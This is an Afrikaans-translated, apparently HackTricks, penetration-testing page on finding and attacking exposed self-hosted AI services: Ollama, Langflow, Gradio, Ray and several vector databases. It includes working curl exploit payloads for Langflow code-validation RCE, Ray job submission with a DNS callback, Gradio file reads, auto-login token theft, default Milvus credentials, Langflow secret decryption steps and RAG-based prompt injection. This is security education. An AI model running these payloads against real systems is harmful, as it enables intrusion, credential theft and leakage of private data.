# <span class="translation-source-anchor" id="exposed-self-hosted-ai-services"></span>Self-gehoste KI-dienste wat blootgestel is

{{#include ../banners/hacktricks-training.md}}

Spanne wat KI-funksies bou, laat dikwels hul eie modelomgewings, agentbouers, demonstrasie-koppelvlakke, rekenaarklusters en vektordatabasisse loop. Baie van hierdie nutsmiddels is ontwerp vir ’n skootrekenaar of ’n geslote laboratoriumnetwerk, en het dus **geen verstekverifikasie nie** of word met ’n verifikasiewaarskuwing geaktiveer. Wanneer so ’n diens vir ’n aanvaller bereikbaar is, val die impak gewoonlik in een van hierdie groepe:

- Gratis gebruik van GPU’s en modelle, en diefstal van private modelle.
- Lekkasie van aanwysings, dokumente en inbeddings.
- Lekkasie van geheime uit die prosesomgewing (LLM-verskaffersleutels, wolkgeloofsbriewe).
- Kode-uitvoering, omdat sommige van hierdie API’s kode laat loop **as ’n funksie**.

Hierdie bladsy beskryf hoe om hierdie dienste te vind en wat om op elke tipe API te toets. Vir die verharding van ’n selfgehuisveste afleidingsbediener en die llama.cpp `/slots`-lek, sien [verharding van selfgehuisveste LLM-afleiding](AI-Self-Hosted-LLM-Inference-Hardening.md#prompt-leakage-via-debug-and-monitoring-endpoints). Vir kwaadwillige modelleêrs, sien [RCE in KI-modelle](AI-Models-RCE.md).

## <span class="translation-source-anchor" id="fingerprinting"></span>Vingerafdrukke

Stuur hierdie versoeke sonder geloofsbriewe. ’n JSON-antwoord met die verwagte velde identifiseer die produk, en dikwels ook die weergawe, wat aandui watter van die onderstaande kontroles van toepassing is. Die poorte is die gedokumenteerde verstekpoorte of die poorte wat in die amptelike uitvoervoorbeelde gebruik word voorbeelde.<sup>[[1]](#references)[[2]](#references)[[3]](#references)[[4]](#references)[[5]](#references)[[6]](#references)[[7]](#references)[[8]](#references)[[9]](#references)[[10]](#references)[[11]](#references)[[12]](#references)[[13]](#references)[[14]](#references)</sup>

| Produk | Algemene poort | Versoek sonder verifikasie | Wat dit identifiseer |
| --- | --- | --- | --- |
| Ollama | 11434 | `GET /api/version`, `GET /api/tags` | Weergawe-JSON, lys van plaaslike modelle |
| Langflow | 7860 | `GET /api/v1/version` | Langflow-weergawe-JSON |
| Gradio | 7860 | `GET /config` | Toepassingskonfigurasie met die Gradio-weergawe en komponent-ID’s |
| Ray-kontroleskerm | 8265 | `GET /api/version`, `GET /api/jobs/` | `ray_version`, lys van ingediende take |
| Chroma | 8000 | `GET /api/v2/heartbeat`, `GET /api/v2/version` | Heartbeat-waarde, Chroma-weergawe |
| Qdrant | 6333 | `GET /`, `GET /collections` | Qdrant-weergawe, versamelinglys |
| Weaviate | - | `GET /v1/meta`, `GET /v1/schema` | Weaviate-weergawe, klasse |
| Milvus | 19530 | `POST /v2/vectordb/collections/list` | Versamelinglys, of ’n stawingsfout |

Hierdie dienste word ook dikwels agter ’n omgekeerde instaanbediener onder ’n padvoorvoegsel gepubliseer (byvoorbeeld `/ollama/` of `/ray/`), so herhaal die versoeke onder enige voorvoegsel wat in JavaScript-bundels of API-dokumentasie gevind word.

## <span class="translation-source-anchor" id="unauthenticated-inference-and-model-management-apis"></span>Ongestaafde afleiding- en modelbestuur-API’s

Modeluitvoerders stel gewoonlik ’n enkele REST-API beskikbaar wat afleidingsroetes met administratiewe roetes meng. Ollama is ’n goeie voorbeeld. Dit het geen ingeboude stawing nie en bind by verstek aan `127.0.0.1:11434`, terwyl `OLLAMA_HOST` die bindadres verander.<sup>[[1]](#references)[[15]](#references)</sup> Die amptelike Docker-beeld stel `OLLAMA_HOST=0.0.0.0:11434` binne die houer in, verklaar `EXPOSE 11434` en het geen `USER`-instruksie nie, dus loop die bediener as root in die houer.<sup>[[16]](#references)</sup> `EXPOSE` publiseer nie die poort op die gasheer nie, dus hang bereikbaarheid vanaf die gasheer van die ontplooiing af. Die gedokumenteerde `docker run`-opdragte gebruik `-p 11434:11434`, en Docker publiseer so ’n kartering op alle gasheerkoppelvlakke tensy ’n gasheer-IP verskaf word.<sup>[[17]](#references)[[18]](#references)</sup>

Wat elke groep roetes ’n aanvaller bied:<sup>[[2]](#references)</sup>

| Roetes | Impak wanneer daar geen stawing is nie |
| --- | --- |
| `GET /api/tags`, `GET /api/ps` | Lys van plaaslike en gelaaide modelle, insluitend private pasgemaakte modelle |
| `POST /api/show` | Modelbesonderhede, insluitend die Modelfile, sjabloon en **stelselopdrag** |
| `POST /api/generate`, `/api/chat`, `/api/embed` | Gratis afleiding op die slagoffer se hardeware |
| `POST /api/pull`, `/api/push` | Laat die bediener ’n model van ’n aanvallersgekose register aflaai, of ’n model daarheen oplaai |
| `POST /api/create`, `/api/copy`, `DELETE /api/delete` | Skep, oorskryf of skrap modelle |

```bash
curl -s http://target:11434/api/tags
curl -s http://target:11434/api/show -d '{"model":"<name from /api/tags>"}'
# Outbound fetch to a registry you control: only look for the callback
curl -s http://target:11434/api/pull -d '{"model":"<your-host>/library/test:latest","insecure":true}'
```

’n Modell lys wat sonder aanmeldbewyse teruggestuur word, bewys reeds die blootstelling. Pasgemaakte modelle bevat dikwels ’n interne stelselopdrag in `/api/show`. ’n Trekaksie na jou gasheer bewys dat die bediener manifeste van aanvallergekose registers afhaal. ’n `/api/push` na jou register verander die blootstelling in modeldiefstal. Moenie roetes vir skep of uitvee op werklike teikens aanroep nie.

Registertrekke is ook ’n aanvalsvlak vir ontleders, omdat die bediener blobs stoor met waardes uit die afgeleë manifest. In Probllama (CVE-2024-37032, reggestel in Ollama 0.1.34) is die manifest se `digest` sonder validering as ’n lêernaam gebruik. ’n Kwaadwillige register kon dus lêers buite die blobs-gids skryf met `../`-reekse. Deur ’n geplante manifest te stoot waarvan die digest na ’n plaaslike lêer verwys het, is daardie lêer aan die aanvaller se register uitgelek. Wiz het RCE in Docker bereik, waar die bediener as wortel loop, deur ’n gedeelde biblioteek te skryf en dit by `/etc/ld.so.preload` te voeg, en daarna `/api/chat` aan te roep sodat ’n nuwe proses dit laai.<sup>[[15]](#references)</sup> Wanneer ’n uitvoerder van willekeurige registers af kan trek, kyk hoe dit manifestvelde in paaie omskakel.

## <span class="translation-source-anchor" id="apis-that-execute-code-by-design"></span>API’s wat doelbewus kode uitvoer

Verwant: [Flowise-werkvloeikode-oorheersings per versoek](../pentesting-web/server-side-javascript-injection.md#per-request-workflow-code-overrides-flowise).

### <span class="translation-source-anchor" id="job-submission-apis"></span>Taakindienings-API’s

Verspreide rekenaarraamwerke behandel kode-uitvoering as hul hooffunksie. Die Ray Jobs-API op die dashboardpoort (8265) aanvaar ’n `entrypoint`-dopopdrag en voer dit op die tros uit.<sup>[[19]](#references)</sup> Die Oligo ShadowRay-navorsing meld dat die Jobs-API geen magtiging vereis nie en dat die dashboard aan `0.0.0.0` bind. Die ooreenstemmende CVE-2023-48022 is betwisbaar omdat Ray verwag dat dit slegs binne ’n beheerde netwerk gebruik word.<sup>[[20]](#references)</sup> Ray het opsionele tokenstawing (`RAY_AUTH_MODE=token`) in 2.52.0 bygevoeg. Ray 2.59 aktiveer dit by verstek vir plaaslike trosse wat met `ray.init()` begin word; `ray start --head` kan steeds sonder stawing begin as geen token beskikbaar is nie. Ray dokumenteer ’n breër uitrol van verstekstawing vir 2.61, dus gaan die ontplooide weergawe en beginmodus na eerder as om te aanvaar dat die dashboard oop is.<sup>[[21]](#references)</sup>

```bash
curl -s http://target:8265/api/version
curl -s http://target:8265/api/jobs/   # existing entrypoints often contain secrets
# Only if the scope allows code execution: DNS callback as proof
curl -s -X POST http://target:8265/api/jobs/ -H 'Content-Type: application/json' \
  -d '{"entrypoint":"nslookup <oast-host>","runtime_env":{}}'
```

Dashboards van hierdie soort het ook helperroetes wat die moeite werd is om op ou weergawes te toets. Voor Ray 2.8.1 het `/log_proxy?url=` enige HTTP(S)-URL gaan haal (SSRF na wolkmetadata), en `/api/v0/logs/file` ’n arbitrêre `filename`-pad aanvaar; albei sonder stawing.<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="code-validation-endpoints-that-run-function-definitions"></span>Kode-“validering”-eindpunte wat funksiedefinisies uitvoer

Agentbouers wat pasgemaakte Python-komponente aanvaar, “valideer” die kode soms deur dit met `ast` te ontleed en slegs die funksiedefinisies met `exec()` uit te voer. Dit is nie veilig nie. Python evalueer **versierders en verstekargumentwaardes wanneer dit die funksie definieer**, dus word kode wat daar geplaas is, uitgevoer selfs al word die funksieliggaam nooit uitgevoer nie. Langflow se `POST /api/v1/validate/code` het so gewerk, en was voor 1.3.0 nie met stawing beskerm nie (CVE-2025-3248). As ’n uitsondering gegooi word wat die opdraguitvoer bevat, stuur die eindpunt die uitvoer in die antwoord terug:<sup>[[22]](#references)</sup>

```bash
# Decorator variant
curl -s -X POST -H 'Content-Type: application/json' http://target:7860/api/v1/validate/code \
  -d '{"code": "@exec(\"raise Exception(__import__(\\\"subprocess\\\").check_output(\\\"id\\\"))\")\ndef foo():\n  pass"}'
# Default-argument variant
curl -s -X POST -H 'Content-Type: application/json' http://target:7860/api/v1/validate/code \
  -d '{"code":"def foo(cmd=exec(\"raise Exception(__import__(\\\"subprocess\\\").check_output(\\\"id\\\"))\")):\n  pass"}'
```

Toets enige eindpunt wat gebruikerskode saamstel, lint of “nagaan” vir hierdie patroon, en verkies ’n DNS-terugbel as bewys.

#### <span class="translation-source-anchor" id="recover-encrypted-langflow-variables"></span>Herstel geënkripteerde Langflow-veranderlikes

Nadat kode-uitvoering in die Langflow-proses verkry is, soek na die databasis en die instansiegeheim in `LANGFLOW_SECRET_KEY` of die gegenereerde `secret_key`-lêer.<sup>[[34]](#references)[[37]](#references)</sup> Die lêer is in ’n gerapporteerde houer gevind by `/app/data/.cache/langflow/secret_key`, maar albei paaie hang van die ontplooiing af.<sup>[[34]](#references)</sup> Langflow enkripteer rye van die tipe `Credential` in sy `variable`-tabel met Fernet.<sup>[[34]](#references)[[36]](#references)</sup> Doen navrae vir dié rye en gebruik `user_id` om die eienaar van elke gestoorde geheim te identifiseer.<sup>[[37]](#references)</sup>

```sql
SELECT name, user_id, value FROM variable WHERE type = 'Credential';
```

Gebruik die dekripteringshulpmiddel van die geïnstalleerde Langflow-vrystelling, eerder as om die instansiegeheim direk aan Fernet deur te gee.<sup>[[34]](#references)[[35]](#references)</sup> Tot en met weergawe 1.10.0 het kort geheime (minder as 32 karakters) ’n Fernet-sleutel opgelewer deur Python se `random` met ’n saadwaarde te gebruik. Vanaf weergawe 1.10.1 lei nuwe enkripsie die sleutel met SHA-256 af, terwyl `get_fernet_for_decryption()` steeds ouer syferteks kan lees met ’n terugval na die verouderde sleutel.<sup>[[34]](#references)[[35]](#references)</sup> Langer geheime volg ’n afsonderlike tak vir base64-opvulling, dus hang die korrekte sleutelafleiding af van sowel die sleutellengte as die vrystelling.<sup>[[34]](#references)[[35]](#references)</sup> Vir verdere toegang vanaf dieselfde houer, sien [blootstelling van die looptydsok](../linux-hardening/containers-namespaces/container-security/runtime-api-and-daemon-exposure.md) en [wolk-instansiemetadata](../linux-hardening/post-exploitation/cloud-instance-metadata.md).

### <span class="translation-source-anchor" id="auto-login-and-default-superuser-token-routes"></span>Outomatiese aanmelding en verstekroetes vir supergebruikertokens

Gereedskap vir enkelgebruikers word dikwels met ’n kortpad gelewer wat elke besoeker as die administrateur aanmeld. In Langflow gee `AUTO_LOGIN`, wanneer dit geaktiveer is, `GET /api/v1/auto_login` tokens vir die verstek-supergebruiker aan enige oproeper terug. Wanneer dit gedeaktiveer is, antwoord die roete `Auto login is disabled.`.<sup>[[23]](#references)</sup> Langflow OSS 1.0.0 tot 1.10.0 het dit by verstek geaktiveer (CVE-2026-9103). Deur dit met die geverifieerde kodevalideringsroete hierbo te koppel, word RCE sonder verifikasie herstel (CVE-2026-9198, gerapporteer deur Harish Kolla).<sup>[[24]](#references)[[25]](#references)[[33]](#references)</sup> Huidige amptelike vrystellingpakkette en Docker-beelde deaktiveer outomatiese aanmelding en vereis ’n supergebruik wagwoord, maar ontwikkelingstakke hou dit geaktiveer.<sup>[[3]](#references)</sup>

```bash
TOKEN=$(curl -s http://target:7860/api/v1/auto_login | jq -r .access_token)
curl -s -H "Authorization: Bearer $TOKEN" http://target:7860/api/v1/users/whoami
```

Selfs sonder kode-uitvoering gee ’n supergebruikertoken toegang tot elke vloei en die gestoorde verskafferbewyse. Vir ’n verwante voorvereistekontrole in outomatiese toetsing, sien [Web Black-Box AI Pentester Bots](Web-Black-Box-AI-Pentester-Bots.md).

## <span class="translation-source-anchor" id="file-serving-and-rpc-routes-in-ml-demo-uis"></span>Lêerdienste- en RPC-roetes in ML-demonstrasie-koppelvlakke

ML-demonstrasieraamwerke bedien opgelaaide en gegenereerde lêers deur ’n generiese roete en laat die voorkant bedienerkant-komponenthulpfunksies aanroep. Gradio stel `/config`, `/upload` en `/file=<path>` hiervoor bloot.<sup>[[5]](#references)</sup> Twee patrone is die moeite werd om in enige soortgelyke raamwerk te toets:

- **Padtraversering vanuit ’n oplaaiondergids:** as die lêerroete net kontroleer dat die pad binne die tydelike vouer begin, laai ’n lêer op om ’n ondergids te skep, en navigeer dan daaruit met `../` of `%2e%2e%2f`. Gradio 4.0 tot 4.10 (CVE-2023-51449) was op hierdie manier kwesbaar.<sup>[[26]](#references)[[27]](#references)</sup> Stuur die versoek met `curl --path-as-is` sodat die kliënt nie die pad normaliseer nie.
- **Willekeurige metodeversending:** ’n eindpunt wat `getattr(component, fn_name)` met gebruikersinvoer aanroep, laat die aanvaller interne hulpfunksies aanroep. Voor 4.13.0 het Gradio se `/component_server` dit gedoen. In 4.3 tot 4.12 het `move_resource_to_block_cache` enige plaaslike lêer na die kas gekopieer, waar `/file=` dit kon aflaai. In 3.47 tot 3.50.2 het ander hulpfunksies lêerlees en SSRF met volledige lees moontlik gemaak.<sup>[[26]](#references)[[28]](#references)</sup> ’n Gelapte bediener antwoord `Function not found.` vir hulpfunksies wat nie as bedienerfunksies gemerk is nie.<sup>[[28]](#references)</sup>

```bash
curl -s http://target:7860/config | jq '.components[].id'
curl -s http://target:7860/component_server -H 'Content-Type: application/json' \
  -d '{"component_id":"1","data":"/etc/hostname","fn_name":"move_resource_to_block_cache","session_hash":"aaa"}'
curl -s 'http://target:7860/file=<returned_path>'
```

Op Hugging Face Spaces is die Space-geheime omgewingsveranderlikes, dus is `/proc/self/environ` die waardevolste lêer. Horizon3 het dit met ’n HTTP-`Range`-kopskrif gelees.<sup>[[26]](#references)</sup>

## <span class="translation-source-anchor" id="vector-databases-used-by-rag"></span>Vektordatabasisse wat deur RAG gebruik word

RAG stoor brokkies van die oorspronklike dokumente, hul inbeddings en metadata in ’n vektordatabasis, en die assistent plaas die beste resultate in sy prompt. Leestoegang lek dus die **platteteks van private dokumente**. Skryftoegang laat ’n aanvaller toe om brokkies in te voeg wat later in ander gebruikers se prompts teruggekry word; dit is volgehoue indirekte prompt-inspuiting (sien [AI Prompts](AI-Prompts.md#third-party-or-indirect-prompt-injection)).

Vir selfgehoste vektordatabasisse, kontroleer of verifikasie opgestel is of anonieme toegang geaktiveer is:

- **Qdrant**: selfontplooide instansies luister op alle koppelvlakke sonder verifikasie. Wanneer dit opgestel is, word die sleutel in die `api-key`-kopskrif of as `Authorization: Bearer` geplaas. Leesalleen- en sleutels per versameling kan bestaan.<sup>[[11]](#references)</sup>
- **Chroma**: verifikasie is by verstek gedeaktiveer. Tokenverifikasie gebruik `Authorization` of `X-Chroma-Token`.<sup>[[29]](#references)</sup>
- **Weaviate**: versoeke sonder geloofsbriewe word as `user: anonymous` geverifieer wanneer anonieme toegang geaktiveer is, en kry die toestemmings wat daardie gebruiker het.<sup>[[30]](#references)</sup>
- **Milvus**: verifikasie is afgeskakel tensy `common.security.authorizationEnabled` `true` is. Wanneer dit aangeskakel is, het die verstekgebruiker `root` die wagwoord `Milvus`, en die tok formaat is `username:password`.<sup>[[31]](#references)[[14]](#references)</sup>

’n Antwoord wat private data sonder geloofsbriewe bevat, dui op blootstelling. Wanneer verifikasie geaktiveer is, beoordeel enige onveranderde verstekrekening afsonderlik:<sup>[[12]](#references)[[10]](#references)[[13]](#references)[[14]](#references)</sup>

```bash
curl -s http://target:6333/collections
curl -s -X POST http://target:6333/collections/<name>/points/scroll -H 'Content-Type: application/json' -d '{"limit":3,"with_payload":true}'
curl -s http://target:8000/api/v2/tenants/default_tenant/databases/default_database/collections
curl -s 'http://target:<weaviate-port>/v1/objects?limit=3'
curl -s -X POST http://target:19530/v2/vectordb/collections/list -H 'Authorization: Bearer root:Milvus' -H 'Content-Type: application/json' -d '{}'
```

Kontroleer of die loonvragte dokumentteks, gebruikeridentifiseerders of huurdername bevat. Om skryftoegang aan te toon sonder om produksiedata te beskadig, skep en verwyder onmiddellik daarna ’n leë versameling met ’n duidelike naam, en doen dit slegs wanneer die omvang dit toelaat.

Verifikasie op hierdie bedieners kan ook te laat plaasvind. In Chroma se Python FastAPI-bediener (1.0.0 tot minstens 1.5.8, CVE-2026-45829) het die roete vir die skep van versamelings die kliëntverskafde inbeddingsfunksie gebou voordat die verifikasiekontrole plaasgevind het. ’n Konfigurasie wat na ’n aanvaller-beheerde Hugging Face-model met `trust_remote_code: true` verwys het, het die aanvaller se kode uitgevoer, selfs toe die versoek afgekeur is. Die Rust-voorkant is nie geraak nie.<sup>[[32]](#references)</sup> Wanneer ’n versoek model- of inprop-konfigurasie bevat, toets dit sonder geloofsbriewe en let op vir ’n uitgaande haalversoek na jou modelbewaarplek.

## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [Ollama-FAQ](https://github.com/ollama/ollama/blob/main/docs/faq.mdx)
- [2] [Ollama API-dokumentasie](https://github.com/ollama/ollama/blob/main/docs/api.md)
- [3] [Langflow README](https://github.com/langflow-ai/langflow/blob/main/README.md)
- [4] [Langflow-bronkode - API v1-eindpunte](https://github.com/langflow-ai/langflow/blob/main/src/backend/base/langflow/api/v1/endpoints.py)
- [5] [Gradio-bronkode - routes.py](https://github.com/gradio-app/gradio/blob/main/gradio/routes.py)
- [6] [Gradio-bronkode - http_server.py](https://github.com/gradio-app/gradio/blob/main/gradio/http_server.py)
- [7] [Ray-bronkode - job_head.py](https://github.com/ray-project/ray/blob/master/python/ray/dashboard/modules/job/job_head.py)
- [8] [Bishop Fox - Ray, weergawes 2.6.3, 2.8.0](https://bishopfox.com/blog/ray-versions-2-6-3-2-8-0)
- [9] [Chroma-bronkode - Python-kliëntverstekwaardes](https://github.com/chroma-core/chroma/blob/main/chromadb/__init__.py)
- [10] [Chroma-bronkode - FastAPI-bedienerroetes](https://github.com/chroma-core/chroma/blob/main/chromadb/server/fastapi/__init__.py)
- [11] [Qdrant - Sekuriteit](https://qdrant.tech/documentation/security/)
- [12] [Qdrant OpenAPI-spesifikasie](https://github.com/qdrant/qdrant/blob/master/docs/redoc/master/openapi.json)
- [13] [Weaviate OpenAPI-spesifikasie](https://github.com/weaviate/weaviate/blob/main/openapi-specs/schema.json)
- [14] [Milvus - Koppel aan Milvus-bediener](https://milvus.io/docs/connect-to-milvus-server.md)
- [15] [Wiz - Probllama: Kwesbaarheid vir afgeleë kode-uitvoering in Ollama (CVE-2024-37032)](https://www.wiz.io/blog/probllama-ollama-vulnerability-cve-2024-37032)
- [16] [Ollama-Dockerfile](https://github.com/ollama/ollama/blob/main/Dockerfile)
- [17] [Ollama Docker-dokumentasie](https://github.com/ollama/ollama/blob/main/docs/docker.mdx)
- [18] [Docker - Publishing and exposing ports](https://docs.docker.com/get-started/docker-concepts/running-containers/publishing-ports/)
- [19] [Ray-take REST-API](https://docs.ray.io/en/latest/cluster/running-applications/job-submission/rest.html)
- [20] [Oligo - ShadowRay: Eerste bekende aanvalveldtog wat KI-werkladings teiken en in die natuur uitgebuit is](https://www.oligo.security/blog/shadowray-attack-ai-workloads-actively-exploited-in-the-wild)
- [21] [Ray-token-verifikasie](https://docs.ray.io/en/latest/ray-security/token-auth.html)
- [22] [Horizon3.ai - Onveilig teen enige spoed: Misbruik van Python Exec vir ongemagtigde RCE in Langflow AI](https://horizon3.ai/attack-research/disclosures/unsafe-at-any-speed-abusing-python-exec-for-unauth-rce-in-langflow-ai/)
- [23] [Langflow-bronkode - aanmeldroeteerder](https://github.com/langflow-ai/langflow/blob/main/src/backend/base/langflow/api/v1/login.py)
- [24] [NVD - CVE-2026-9103](https://nvd.nist.gov/vuln/detail/CVE-2026-9103)
- [25] [NVD - CVE-2026-9198](https://nvd.nist.gov/vuln/detail/CVE-2026-9198)
- [26] [Horizon3.ai - Uitbuiting van lêerlees-kwesbaarhede in Gradio om geheime uit Hugging Face Spaces te steel](https://horizon3.ai/attack-research/disclosures/exploiting-file-read-vulnerabilities-in-gradio-to-steal-secrets-from-hugging-face-spaces/)
- [27] [Gradio-veiligheidsadvies GHSA-6qm2-wpxq-7qh2](https://github.com/gradio-app/gradio/security/advisories/GHSA-6qm2-wpxq-7qh2)
- [28] [Gradio-regstellingscommit vir `/component_server`](https://github.com/gradio-app/gradio/commit/24a583688046867ca8b8b02959c441818bdb34a2)
- [29] [Chroma-kookboek - Chroma-inheemse verifikasie](https://cookbook.chromadb.dev/security/legacy-auth/)
- [30] [Weaviate - Verifikasie](https://docs.weaviate.io/weaviate/configuration/authentication)
- [31] [Milvus - Verifieer gebruikerstoegang](https://milvus.io/docs/authenticate.md)
- [32] [HiddenLayer - ChromaToast word voor verifikasie bedien](https://www.hiddenlayer.com/research/chromatoast-served-pre-auth)
- [33] [IBM-sekuriteitsbulletin - Afgeleë kode-uitvoering sonder verifikasie via omseiling van outomatiese aanmelding en kodevalidering (CVE-2026-9198)](https://www.ibm.com/support/pages/node/7278927)
- [34] [Langflow-advies — swak Fernet-sleutelafleiding en geloofsbrieffherwinning](https://github.com/langflow-ai/langflow/security/advisories/GHSA-jxw3-mjmx-3pqm)
- [35] [Langflow-verifikasiesleutelafleiding en dekripsiebron](https://github.com/langflow-ai/langflow/blob/main/src/backend/base/langflow/services/auth/utils.py)
- [36] [Langflow-veranderlikebergingsbron](https://github.com/langflow-ai/langflow/blob/main/src/backend/base/langflow/services/variable/service.py)
- [37] [VulnCheck — Dieselfde aanvaller, ander deur](https://www.vulncheck.com/blog/microsoft-secret-hunter)
